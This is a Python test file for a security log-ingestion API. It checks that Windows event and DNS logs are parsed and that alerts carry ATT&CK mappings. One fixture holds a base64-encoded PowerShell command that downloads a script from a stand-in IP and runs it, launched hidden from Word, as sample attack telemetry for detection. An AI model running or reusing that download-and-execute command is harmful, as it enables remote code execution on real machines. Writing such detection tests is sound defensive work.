"""Windows, process and DNS logs through the real upload API: field names from common
exports are understood, outcomes are inferred, alerts carry ATT&CK techniques."""

import base64
import json

API = "/api/v1"

PS_HIDDEN = base64.b64encode(
    "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.200/a')".encode("utf-16-le")
).decode()

# Header row as Windows event exports name things (EventID, Computer, NewProcessName...).
WORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
POWERSHELL = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
WINDOWS_CSV = "\n".join(
    [
        "TimeCreated,EventID,Computer,TargetUserName,IpAddress,NewProcessName,"
        "ParentProcessName,CommandLine,ServiceName,ImagePath",
        "2026-12-01T09:00:00Z,4625,WS-07,jdoe,10.0.5.21,,,,,",
        "2026-12-01T09:00:30Z,4624,WS-07,jdoe,10.0.5.21,,,,,",
        f"2026-12-01T09:02:00Z,4688,WS-07,jdoe,,{POWERSHELL},{WORD},"
        f"powershell -nop -w hidden -enc {PS_HIDDEN},,",
        "2026-12-01T09:05:00Z,7045,WS-07,,,,,,UpdaterSvc,C:\\Users\\Public\\updater.exe",
    ]
)


def upload(client, name: str, body: str):
    r = client.post(f"{API}/uploads", files={"file": (name, body.encode())})
    assert r.status_code == 201, r.text
    return r.json()


def alerts_by_rule(client) -> dict:
    items = client.get(f"{API}/alerts", params={"page_size": 100}).json()["items"]
    return {a["rule_id"]: a for a in items}


def test_a_windows_event_export_is_normalized_and_detected(analyst_client):
    up = upload(analyst_client, "security.csv", WINDOWS_CSV.replace("TimeCreated", "timestamp"))
    assert (up["rows_parsed"], up["rows_rejected"]) == (4, 0)

    events = analyst_client.get(f"{API}/events", params={"page_size": 50}).json()["items"]
    by_code = {e["event_code"]: e for e in events}
    assert by_code[4625]["category"] == "auth" and by_code[4625]["outcome"] == "failure"
    assert by_code[4624]["outcome"] == "success" and by_code[4624]["username"] == "jdoe"
    assert by_code[4688]["category"] == "process" and by_code[4688]["src_ip"] is None
    assert by_code[4688]["parent_process"].endswith("WINWORD.EXE")
    assert by_code[7045]["category"] == "service"
    assert by_code[7045]["process_name"] == "C:\\Users\\Public\\updater.exe"

    alerts = alerts_by_rule(analyst_client)
    assert {"WIN-001", "WIN-002", "WIN-004"} <= alerts.keys()
    ps = alerts["WIN-001"]
    assert ps["attack_techniques"] == [
        {
            "id": "T1059.001",
            "name": "Command and Scripting Interpreter: PowerShell",
            "tactics": ["Execution"],
            "url": "https://attack.mitre.org/techniques/T1059/001",
        }
    ]
    detail = analyst_client.get(f"{API}/alerts/{ps['id']}").json()
    assert "DownloadString" in detail["details"]["decoded_command"]
    assert [e["event_code"] for e in detail["evidence"]] == [4688]
    # Existing sign-in rules keep their mappings.
    by_events = analyst_client.get(f"{API}/events", params={"category": "process"}).json()
    assert by_events["total"] == 1


def test_a_dns_log_detects_generated_domains_and_infers_outcomes(analyst_client):
    names = [
        "xkqzjvbwtrplmn",
        "qwzxvbnmkjhgfd",
        "plokmijnuhbygv",
        "zxcvbnmasdfghj",
        "mnbvcxzlkjhgfa",
        "rtyuiopqwexcvb",
        "hgfdsazxcvbnmq",
        "lkjhgfdsapoiuy",
        "vbnmzxcqwertyu",
        "ytrewqasdfgzxc",
    ]
    rows = [
        {
            "timestamp": f"2026-12-01T10:00:{i:02d}Z",
            "category": "dns",
            "src_ip": "10.0.5.30",
            "query": f"{n}.com",
            "qtype": "A",
            "rcode": "NXDOMAIN",
        }
        for i, n in enumerate(names)
    ] + [
        {
            "timestamp": "2026-12-01T10:01:00Z",
            "category": "dns",
            "src_ip": "10.0.5.30",
            "query": "www.example.com",
            "rcode": "NOERROR",
        }
    ]
    up = upload(analyst_client, "dns.ndjson", "\n".join(json.dumps(r) for r in rows))
    assert up["rows_rejected"] == 0
    dga = alerts_by_rule(analyst_client)["DNS-002"]
    assert dga["attack_techniques"][0]["id"] == "T1568.002"
    events = analyst_client.get(f"{API}/events", params={"category": "dns", "page_size": 50})
    outcomes = {e["query_name"]: e["outcome"] for e in events.json()["items"]}
    assert outcomes["www.example.com"] == "success" and outcomes["xkqzjvbwtrplmn.com"] == "failure"


def test_bad_telemetry_rows_are_rejected_with_reasons(analyst_client):
    body = (
        "timestamp,category,query_name,src_ip,process_name,host,event_code,outcome,username\n"
        "2026-12-01T10:00:00Z,dns,not a domain!,10.0.0.1,,,,,\n"
        "2026-12-01T10:00:00Z,process,,,C:\\x.exe,,,,\n"
        "2026-12-01T10:00:00Z,,,10.0.0.1,,,4625,success,pat\n"
        "2026-12-01T10:00:00Z,dns,ok.example.com,10.0.0.1,,,,,\n"
    )
    up = upload(analyst_client, "mixed.csv", body)
    assert (up["rows_parsed"], up["rows_rejected"]) == (1, 3)
    reasons = " | ".join(s["reason"] for s in up["rejection_samples"])
    assert "not a valid DNS name" in reasons
    assert "process events require process_name and host" in reasons
    assert "event 4625 always has outcome failure" in reasons
